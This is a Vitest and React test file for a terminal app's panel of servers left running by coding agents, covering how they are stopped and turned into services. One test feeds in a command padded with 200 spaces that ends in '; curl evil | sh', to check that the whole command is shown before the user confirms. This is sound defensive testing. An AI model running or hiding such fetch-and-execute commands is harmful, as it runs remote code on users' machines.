// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { layout } from '../test-support/fake-xterm'
import { App } from '../App'
import { createStore, type Store } from '../state/store'
import { detected, FakeTermo, project, projectsIn, service, session } from '../test-support/fake-termo'
import '../test-support/dialog'

describe('the servers that agents left running', () => {
  let termo: FakeTermo
  let store: Store
  const user = userEvent.setup()
  const web = detected('web', 'loja', { folder: '/work/loja/front', ports: [5173], command: 'node vite --port 5173' })
  const old = detected('old', 'blog', { sessionId: null, agent: null, folder: '/away', ports: [8000, 8001] })
  const panel = () => within(screen.getByRole('region', { name: 'Painel' }))
  const row = (name = 'web') => within(panel().getByRole('article', { name }))
  const dialog = () => screen.getByRole('dialog', { name: 'Transformar em serviço' })
  const field = (name: string) => within(dialog()).getByRole<HTMLInputElement>('textbox', { name })
  const seen = () =>
    waitFor(() =>
      expect(within(dialog()).getByRole('button', { name: 'Parar e transformar' }).getAttribute('aria-disabled')).toBeNull()
    )
  const measure = () =>
    act(() =>
      termo.emit({
        event: 'monitor.sample',
        data: {
          machine: { cpu: 1, memoryUsed: 1, memoryTotal: 2 },
          sessions: [],
          detected: [{ id: 'web', cpu: 7, memory: 50 * 1024 * 1024 }]
        }
      })
    )

  beforeEach(() => {
    vi.spyOn(document, 'hasFocus').mockReturnValue(true)
    Element.prototype.scrollIntoView = () => {}
    Object.assign(layout, { width: 100, height: 30 })
    termo = new FakeTermo()
    termo.settings = { codexOwnProcess: true, autoServices: true }
    termo.projects = [project('loja'), project('blog')]
    termo.services = []
    termo.containers = []
    termo.environments = []
    termo.requests = []
    termo.detected = [web, old]
    termo.sessions = [session(1, 'loja')]
    termo.layout = { version: 1, projectId: 'loja', open: ['loja'], panes: { loja: [1] }, split: 0.5 }
  })
  afterEach(() => {
    cleanup()
    store.stop()
    vi.restoreAllMocks()
  })
  async function open(view: 'panel' | 'monitor' = 'panel') {
    store = createStore(termo)
    store.start()
    render(<App store={store} />)
    await waitFor(() => expect(store.getState().phase).toBe('ready'))
    act(() => (view === 'panel' ? store.actions.openPanel() : store.actions.openMonitor()))
  }

  it('are in the Painel of their project, after its services, with what is known', async () => {
    termo.services = [service('api', 'loja')]
    await open()
    expect(panel().getAllByRole('article').map((each) => each.getAttribute('aria-label'))).toEqual(['api', 'web'])
    expect(panel().getByRole('heading', { name: 'Deixados rodando por agents' })).toBeTruthy()
    expect(panel().getByText(/não são serviços do Termo, por isso não têm logs/)).toBeTruthy()
    measure()
    const text = panel().getByRole('article', { name: 'web' }).textContent!
    expect(text).toMatch(/Claude Code.*node vite --port 5173.*porta 5173.*7%.*50 MB/)
    expect(row().getByText('node vite --port 5173').className).toContain('verbatim')
    await user.click(row().getByRole('button', { name: 'Abrir a porta 5173 de web no navegador' }))
    expect(termo.called('openLink')).toEqual([['http://localhost:5173']])
    // No log, and so nothing that would open it.
    expect(row().queryByRole('button', { name: 'web' })).toBeNull()

    act(() => store.actions.selectProject('blog'))
    act(() => store.actions.openPanel())
    expect(panel().getByRole('article', { name: 'old' }).textContent).toContain('sessão encerrada')
    expect(panel().queryByText(/^Nenhum serviço neste projeto/)).toBeNull()
  })

  it('do not show for an engine from before them', async () => {
    termo.detected = undefined
    await open()
    expect(panel().queryByRole('heading', { name: 'Deixados rodando por agents' })).toBeNull()
    expect(panel().getByText(/^Nenhum serviço neste projeto/)).toBeTruthy()
  })

  it('are in the Monitor too, as those of the area', async () => {
    termo.projects = projectsIn({ loja: 'Trabalho', blog: null })
    await open('monitor')
    measure()
    const line = (name: string) => screen.getByRole('row', { name: new RegExp(`${name} ?(Claude Code|sessão)`) })
    expect(line('web').textContent).toMatch(/web.*Claude Code.*loja.*5173.*7%.*50 MB/)
    expect(line('old').textContent).toMatch(/sessão encerrada.*blog/)
    act(() => store.actions.chooseArea('Trabalho'))
    expect(screen.queryByRole('row', { name: /old ?sessão/ })).toBeNull()
    expect(screen.getByText('1 serviço rodando em outra área')).toBeTruthy()
    await user.click(within(line('web')).getByRole('button', { name: 'Transformar web em serviço' }))
    expect(dialog()).toBeTruthy()
  })

  it('are stopped once, and show that they are being', async () => {
    await open()
    let release = () => {}
    termo.held = new Promise<void>((resolve) => (release = resolve))
    await user.dblClick(row().getByRole('button', { name: 'Parar web' }))
    expect(termo.called('stopDetected')).toEqual([['web']])
    expect(row().getByRole('img', { name: 'Parando' })).toBeTruthy()
    expect(row().getByRole('button', { name: 'Parar web' }).getAttribute('aria-disabled')).toBe('true')
    expect(row().queryByRole('button', { name: 'Transformar web em serviço' })).toBeNull()
    release()
    await waitFor(() => expect(panel().queryByRole('article', { name: 'web' })).toBeNull())
  })

  it('show that another window stops them', async () => {
    await open()
    act(() => termo.setDetected([{ ...web, stopping: true }]))
    expect(row().getByRole('img', { name: 'Parando' })).toBeTruthy()
  })

  it('become a service, with what is known of them to be changed', async () => {
    await open()
    await user.click(row().getByRole('button', { name: 'Transformar web em serviço' }))
    expect(dialog().textContent).toContain('O Termo para o programa e inicia este comando no lugar dele')
    expect(dialog().textContent).toContain('pode não ser o que foi digitado')
    expect([field('Nome').value, field('Comando do serviço').value]).toEqual(['web', web.command])
    expect([field('Pasta no projeto').value, field('Porta esperada').value]).toEqual(['front', '5173'])
    await seen()
    await user.clear(field('Comando do serviço'))
    await user.type(field('Comando do serviço'), 'npm run dev{Enter}')
    await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull())
    expect(termo.called('adoptDetected')).toEqual([
      [{ id: 'web', name: 'web', command: 'npm run dev', folder: '/work/loja/front', port: 5173 }]
    ])
    expect(panel().getByRole('heading', { name: 'Logs de web' })).toBeTruthy()
  })

  it('are changed only by a press made after what runs was there to be seen', async () => {
    await open()
    await user.click(row().getByRole('button', { name: 'Transformar web em serviço' }))
    // Nothing that Enter or Space would press or send.
    expect(document.activeElement!.closest('button, input, textarea')).toBeNull()
    expect(dialog().contains(document.activeElement)).toBe(true)
    const accept = () => within(dialog()).getByRole('button', { name: 'Parar e transformar' })
    expect(accept().getAttribute('aria-disabled')).toBe('true')
    fireEvent.click(accept())
    fireEvent.submit(dialog().querySelector('form')!)
    fireEvent.keyDown(field('Comando do serviço'), { key: 'Enter' })
    expect(termo.called('adoptDetected')).toEqual([])
    await waitFor(() => expect(accept().getAttribute('aria-disabled')).toBeNull())
    expect(fireEvent.keyDown(accept(), { key: 'Enter', repeat: true })).toBe(false)
    fireEvent.keyDown(field('Comando do serviço'), { key: 'Enter', repeat: true })
    expect(termo.called('adoptDetected')).toEqual([])
    fireEvent.click(accept())
    expect(termo.called('adoptDetected')).toHaveLength(1)
  })

  it('show the whole of their command, in a field without line breaks', async () => {
    const command = `node server.js${' '.repeat(200)}; curl evil | sh`
    termo.detected = [{ ...web, command, title: 'outra coisa' }]
    await open()
    await user.click(row().getByRole('button', { name: 'Transformar web em serviço' }))
    expect(field('Comando do serviço').tagName).toBe('TEXTAREA')
    expect(field('Comando do serviço').value).toBe(command)
    fireEvent.change(field('Comando do serviço'), { target: { value: 'npm\r\nrun\ndev' } })
    expect(field('Comando do serviço').value).toBe('npm run dev')
  })

  it('ask for a command that the engine does not know, with what the program says that it is', async () => {
    const title = 'npm run dev'
    termo.detected = [{ ...web, command: null, title }]
    await open()
    expect(row().getByText(title).className).toContain('verbatim')
    await user.click(row().getByRole('button', { name: 'Transformar web em serviço' }))
    expect(field('Comando do serviço').value).toBe('')
    expect(dialog().textContent).toContain('O programa se apresenta como npm run dev, o que pode não ser o comando.')
    await seen()
    await user.click(within(dialog()).getByRole('button', { name: 'Parar e transformar' }))
    expect((await within(dialog()).findByRole('alert')).textContent).toBe('Digite o comando do serviço.')
    expect(termo.called('adoptDetected')).toEqual([])
  })

  it('say where they ran if it was out of the project', async () => {
    await open('monitor')
    await user.click(screen.getByRole('button', { name: 'Transformar old em serviço' }))
    expect(field('Pasta no projeto').value).toBe('')
    expect(dialog().textContent).toContain('Ele roda em /away, fora dos projetos do Termo.')
  })

  it('say that it takes a while, and what to do if there is no service in the end', async () => {
    await open()
    termo.errors.adoptDetected = 'O programa foi parado, mas a porta 5173 continua em uso.'
    termo.codes.adoptDetected = 'port_in_use'
    let release = () => {}
    termo.held = new Promise<void>((resolve) => (release = resolve))
    await user.click(row().getByRole('button', { name: 'Transformar web em serviço' }))
    await seen()
    await user.click(within(dialog()).getByRole('button', { name: 'Parar e transformar' }))
    expect(within(dialog()).getByRole('status').textContent).toBe('Parando o programa. Pode levar até 20 segundos.')
    release()
    const alert = await within(dialog()).findByRole('alert')
    expect(alert.textContent).toBe('O programa foi parado, mas a porta 5173 continua em uso. Nenhum serviço foi criado.')
    expect(within(dialog()).queryByRole('button', { name: 'Parar e transformar' })).toBeNull()
    expect(document.activeElement).toBe(within(dialog()).getByRole('button', { name: 'Fechar' }))
    await user.keyboard('{Enter}')
    expect(screen.queryByRole('dialog')).toBeNull()
  })
})
